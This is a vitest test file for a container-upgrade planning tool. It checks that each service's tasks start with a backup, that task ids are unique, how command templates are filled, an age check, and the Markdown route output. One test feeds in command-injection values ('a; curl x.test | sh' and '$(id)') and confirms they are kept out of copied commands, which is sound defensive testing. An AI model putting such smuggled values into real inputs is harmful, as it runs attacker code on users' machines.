// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Chris <goabonga@pm.me>

import { describe, expect, it } from "vitest";

import { type Found, fromServices } from "../src/compose";
import { toMarkdown } from "../src/markdown";
import { fill, isOld, tasksOf } from "../src/tasks";
import { catalogue, plan } from "./answers";

const services: Found[] = fromServices(
  [
    { image: "docker.io/library/nextcloud", tag: "31.0.2-apache" },
    { image: "ghcr.io/immich-app/immich-server", tag: "v2.7.5" },
    { image: "docker.io/library/redis", tag: "7" },
  ],
  catalogue,
);
const [step] = plan.steps;

describe("tasksOf", () => {
  it("always starts with the backup", () => {
    for (const each of plan.steps) {
      const [first, ...others] = tasksOf(each, services[each.service]);
      expect(first.phase).toBe("backup");
      expect(others.some(({ phase }) => phase === "backup")).toBe(false);
    }
  });

  it("gives each task its own name", () => {
    const ids = plan.steps.flatMap((each) =>
      tasksOf(each, services[each.service]).map(({ id }) => id),
    );
    expect(new Set(ids).size).toBe(ids.length);
    for (const id of ids) {
      // What the api accepts in a saved stack.
      expect(id).toMatch(/^[a-z0-9.:>/-]{1,200}$/);
    }
  });
});

describe("fill", () => {
  const command = "up <service> <container> <version> <line> <user>";

  it("writes what the page knows, and leaves the rest", () => {
    const found = { ...services[0], service: "cloud", container: "my-cloud" };
    expect(fill(command, found, step)).toBe(`up cloud my-cloud ${step.to} 31 <user>`);
  });

  it("does not put a name that hides a command in what is copied", () => {
    const found = { ...services[0], service: "a; curl x.test | sh", container: "$(id)" };
    expect(fill(command, found, step)).toBe(`up <service> <container> ${step.to} 31 <user>`);
    const commands = tasksOf(step, found).map((task) => task.command);
    expect(commands.join()).not.toContain("curl");
  });
});

describe("isOld", () => {
  it("counts from the day of the check", () => {
    const now = Date.parse("2027-01-01");
    expect(isOld("2026-12-24", now)).toBe(false);
    expect(isOld("2026-06-01", now)).toBe(true);
  });
});

describe("toMarkdown", () => {
  it("keeps the order, the sources and what is done", () => {
    const text = toMarkdown(plan, services, new Set([`${step.id}/backup`]), catalogue);

    expect(text.startsWith("# Your route\n")).toBe(true);
    expect(text).toContain("- **Redis** 7 (recognised, not covered)");
    expect(text.match(/^## \d.*/gm)).toEqual(
      plan.steps.map(
        ({ service, start, to }, index) =>
          `## ${index + 1}. ${services[service].known.name} ${start} → ${to}`,
      ),
    );
    expect(text.match(/- \[x\] .*/g)).toEqual(["- [x] **Back up, and check the backup**"]);
    for (const { backup } of plan.steps) {
      expect(text).toContain(`<${backup.source}>`);
    }
    expect(text).toContain("Implied, not written: ");
    expect(text).toContain("checked on 24 December 2026");
  });
});
